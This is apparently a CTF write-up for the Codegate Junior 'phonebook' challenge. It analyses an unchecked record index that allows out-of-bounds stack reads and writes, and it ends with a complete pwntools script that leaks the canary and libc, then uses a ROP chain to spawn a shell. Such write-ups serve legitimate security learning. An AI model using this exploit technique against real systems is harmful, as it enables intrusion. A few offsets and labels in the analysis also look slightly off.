---
title: "[Codegate Junior Preliminary Quals] phonebook Write-up"
published: 2026-04-01
category: CTF
description: An analysis of record indexing and stack memory in the Codegate Junior phonebook challenge.
tags: [CTF, writeup, codegate2026]
draft: false
---

# phonebook
Of the pwn challenges, I most enjoyed working on `phonebook`. Its menu and record layout were familiar from the outset.

---
## Static Analysis

### `main()`
```c
/* WARNING: Unknown calling convention -- yet parameter storage is locked */
int init(EVP_PKEY_CTX *ctx)
{
  int iVar1;
  
  memset(ctx,0,0x300); // 768(10launching)
  setvbuf(stdin,(char *)0x0,2,0); // ctfBuffer settings
  setvbuf(stdout,(char *)0x0,2,0);
  iVar1 = setvbuf(stderr,(char *)0x0,2,0);
  return iVar1;
}

int main(void)

{
  int iVar1;
  long in_FS_OFFSET;
  EVP_PKEY_CTX local_318 [776];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28); // I interpret it as the part where the canary is inserted.
  init(local_318);
  do {
    puts("\n=== phonebook ===");
    puts("1. create");
    puts("2. edit");
    puts("3. list");
    puts("4. delete");
    puts("5. exit");
    printf("> ");
    iVar1 = read_int();
    if (iVar1 == 1) {
      create(local_318);
    }
    if (iVar1 == 2) {
      edit(local_318);
    }
    if (iVar1 == 3) {
      list(local_318);
    }
    if (iVar1 == 4) {
      delete(local_318);
    }
  } while (iVar1!= 5);
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}
```

---
### The `EVP_PKEY_CTX` Type
The first question I investigated was the meaning of `EVP_PKEY_CTX` in the decompiled C code. I found the following description:

> In OpenSSL, `EVP_PKEY_CTX` is a context structure that stores the state and configuration of public-key algorithm operations.

The `do while` loop displays the menu, reads the selection, and dispatches the corresponding operation.

The following sections examine each function in turn.

---
### `read_int()`

```c
void read_int(void)
{
  long in_FS_OFFSET;
  char local_28 [24];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  read_line(local_28,0x10);
  atoi(local_28);
  if (local_10!= *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}
```
`read_int()` calls `read_line()` to read up to `0x10` bytes, then uses `atoi()` to convert the input to an integer.

---
### `read_line()`

```c
void read_line(char *param_1,int param_2)
{
  size_t sVar1;
  
  read(0,param_1,(long)param_2);
  sVar1 = strcspn(param_1,"\n");
  param_1[sVar1] = '\0';
  return;
}
```

`read_line()` calls `read()` with the specified size and replaces the first newline with a null byte.

---
### `create()`

```c
void create(long param_1)
{
  int iVar1;
  printf("index: ");
  iVar1 = read_int();
  printf("firstName: ");
  read_line(param_1 + (long)iVar1 * 0x60 + 0x40,0x20); // structure-like layout
  printf("lastName: ");
  read_line(param_1 + (long)iVar1 * 0x60 + 0x20,0x20);
  printf("phoneNumber: ");
  read_line(param_1 + (long)iVar1 * 0x60,0x20);
  return;
}
```
`create()` writes a record at the index supplied by the user. Each record occupies `0x60` bytes.

In memory, the fields appear in the order `phoneNumber`, `lastName`, and `firstName`. Each field occupies `0x20` bytes.

The function does not check the bounds of the index `i`, suggesting that **out-of-bounds (OOB)** access is possible.

---
### `edit()`

```c
void edit(long param_1)
{
  int iVar1;
  
  printf("index: ");
  iVar1 = read_int();
  printf("firstName: ");
  read_line(param_1 + (long)iVar1 * 0x60 + 0x40,0x20);
  printf("lastName: ");
  read_line(param_1 + (long)iVar1 * 0x60 + 0x20,0x20);
  printf("phoneNumber: ");
  read_line(param_1 + (long)iVar1 * 0x60,0x20);
  return;
}
```

`edit` is structurally similar to `create`, so it exposes the same vulnerability.

---
### `list()`
```c
void list(long param_1)
{
  uint local_c;
  
  for (local_c = 0; (int)local_c < 8; local_c = local_c + 1) {
    if (*(char *)(param_1 + (long)(int)local_c * 0x60 + 0x40)!= '\0') {
      printf("[%d] %s %s / %s\n",(ulong)local_c,param_1 + (long)(int)local_c * 0x60 + 0x40,
             param_1 + (long)(int)local_c * 0x60 + 0x20,param_1 + (long)(int)local_c * 0x60);
    }
  }
  return;
}
```

`list()` iterates over the records and prints all three fields whenever `firstName` is nonempty. It uses `%s` without first verifying that each field is null-terminated. This may allow **reads beyond the field boundaries**.

---
### `delete()`

```c
void delete(long param_1)
{
  int iVar1;
  
  printf("index: ");
  iVar1 = read_int();
  memset((void *)(param_1 + (long)iVar1 * 0x60),0,0x60);
  return;
}
```

`delete()` clears the record at the specified index.

---
## Static Analysis: Stack Layout
I examined the assembly to determine where the program stores the records on the stack.

```asm
0010165f f3 0f 1e fa     ENDBR64
00101663 55              PUSH       RBP
00101664 48 89 e5        MOV        RBP,RSP
00101667 48 81 ec        SUB        RSP,0x320
20 03 00 00
0010166e 64 48 8b        MOV        RAX,qword ptr FS:[0x28]
04 25 28 
00 00 00
00101677 48 89 45 f8     MOV        qword ptr [RBP + local_10],RAX
0010167b 31 c0           XOR        EAX,EAX
0010167d 48 8d 85        LEA        RAX=>local_318,[RBP + -0x310]
f0 fc ff ff
```
The starting offset is `RBP-0x310`.

The highest index visited by `list()` is `7`. To assess the extent of **OOB** access, I calculated the start of the record at index `8`:

`struct8 = ($rbp - 0x310) + 8 * 0x60 = ($rbp - 0x10)`

Relative to that starting address, I identified the following ranges:

- `phoneNumber` is `($rbp-0x10) ~ ($rbp+0x0f)`
- `lastName` is `($rbp+0x10) ~ ($rbp+0x2f)`
- `firstName` is `($rbp+0x30) ~ ($rbp+0x3f)`

**Two stack values fall within these ranges:**
- The `canary` is at `$rbp-0x8`.
- The `saved return address` is at `$rbp+0x8`.

The record at index `8` could therefore disclose the canary, the saved return address, and `saved rbp`. I also identified write access through `$rbp+0x3f`.

---
## Reading the Stack Canary

I began by examining the canary.

Although `list()` stops at **index 7**, I could fill the entire **`0x20`-byte field without a newline**.

<a href="https://ibb.co/20w2ZTqc"><img src="https://i.ibb.co/20w2ZTqc/Screenshot-2026-04-01-at-12-04-42-PM.png" alt="A full field at index 7 without a trailing newline" border="0"></a>

The output for index `7` could then extend into the record at index `8`, exposing the canary, saved frame pointer, and return address.

To examine the canary, I placed nine `b'A'` bytes in `phoneNumber` at index `8`. Extracting the canary from the output required careful parsing.

The least significant byte of the canary is null, so I had to overwrite that byte as well. I considered retrieving the **saved frame pointer (SFP)** of `main` in the same way.

The saved frame pointer was of limited use, however, because I could overwrite the return address later.

I therefore focused on the **saved return address** of `main`.

---

## Exploit Script

```py
cat ex.py 
#!/usr/bin/env python3
from pwn import *

context.arch = "amd64"
context.binary = elf = ELF('./prob')
context.log_level = "debug"
context.terminal = ["tmux", "splitw", "-h"]

#HOST, PORT = "host3.dreamhack.games 8296".split()
HOST, PORT = 'localhost 33687'.split()

RET_OFF = 0x2A1CA
RET_G   = 0x2882F
POP_RDI = 0x10F75B
BINSH   = 0x1CB42F
SYSTEM  = 0x58740
EXIT    = 0x47B90

# ================= IO =================
s       = lambda data               : p.send(data)
sa      = lambda delim, data        : p.sendafter(delim, data)
sl      = lambda data               : p.sendline(data)
sla     = lambda delim, data        : p.sendlineafter(delim, data)
r       = lambda num=4096           : p.recv(num)
rl      = lambda                    : p.recvline()
ru      = lambda delim, drop=True   : p.recvuntil(delim, drop)
uu64    = lambda data               : u64(data.ljust(8, b'\x00'))

# ================= CONNECT =================
p = remote(HOST, int(PORT))
libc = ELF('./libc.so.6')

# ================= FUNC =================
def choose(choice):
    sl(str(choice).encode())

def create(idx, first, last=b"\n", phone=b"\n"):
    choose(1)
    sla(b"index: ", str(idx).encode())
    sa(b"firstName: ", first)
    sa(b"lastName: ", last)
    sa(b"phoneNumber: ", phone)
    ru(b"> ")

def edit_phone(payload):
    choose(2)
    sla(b"index: ", b"8")
    sa(b"firstName: ", b"\n")
    sa(b"lastName: ", b"\n")
    sa(b"phoneNumber: ", payload)
    ru(b"> ")

def edit_full(last, phone):
    choose(2)
    sla(b"index: ", b"8")
    sa(b"firstName: ", b"\n")
    sa(b"lastName: ", last)
    sa(b"phoneNumber: ", phone)
    ru(b"> ")

def do_list():
    choose(3)
    return ru(b"> ")

# ================= EXPLOIT =================
def exploit():
    # 1. create
    create(7, b"F" * 32)

    # 2. canary leak
    edit_phone(b"G" * 9)
    out = do_list()
    line = out.split(b"\n")[0]

    marker = b"F" * 32 + b"G" * 9
    idx = line.index(marker) + len(marker)

    canary = b"\x00" + line[idx:].split(b"  / ")[0][:7]
    log.info(f"canary = {canary.hex()}")

    # 3. ret leak
    payload = b"H" * 8 + b"I" + canary[1:] + b"J" * 8
    edit_phone(payload)

    out = do_list()
    line = out.split(b"\n")[0]

    marker = b"F" * 32 + payload
    idx = line.index(marker) + len(marker)

    ret_leak = line[idx:].split(b"  / ")[0][:6]
    ret_addr = uu64(ret_leak)

    libc_base = ret_addr - RET_OFF

    log.info(f"ret = {ret_addr:#x}")
    log.info(f"libc = {libc_base:#x}")

    # 4. ROP
    last = (
        p64(libc_base + POP_RDI)
        + p64(libc_base + BINSH)
        + p64(libc_base + SYSTEM)
        + p64(libc_base + EXIT)
    )

    phone = b"P" * 8 + canary + p64(1) + p64(libc_base + RET_G)

    edit_full(last, phone)

    # 5. trigger
    choose(5)

# ================= RUN =================
if __name__ == "__main__":
    exploit()
    p.interactive()
```

The challenge server was no longer available when I wrote this review, so I ran the challenge locally in Docker and revised the write-up. I was dissatisfied with the original script structure, and a trusted colleague helped me reformat it.
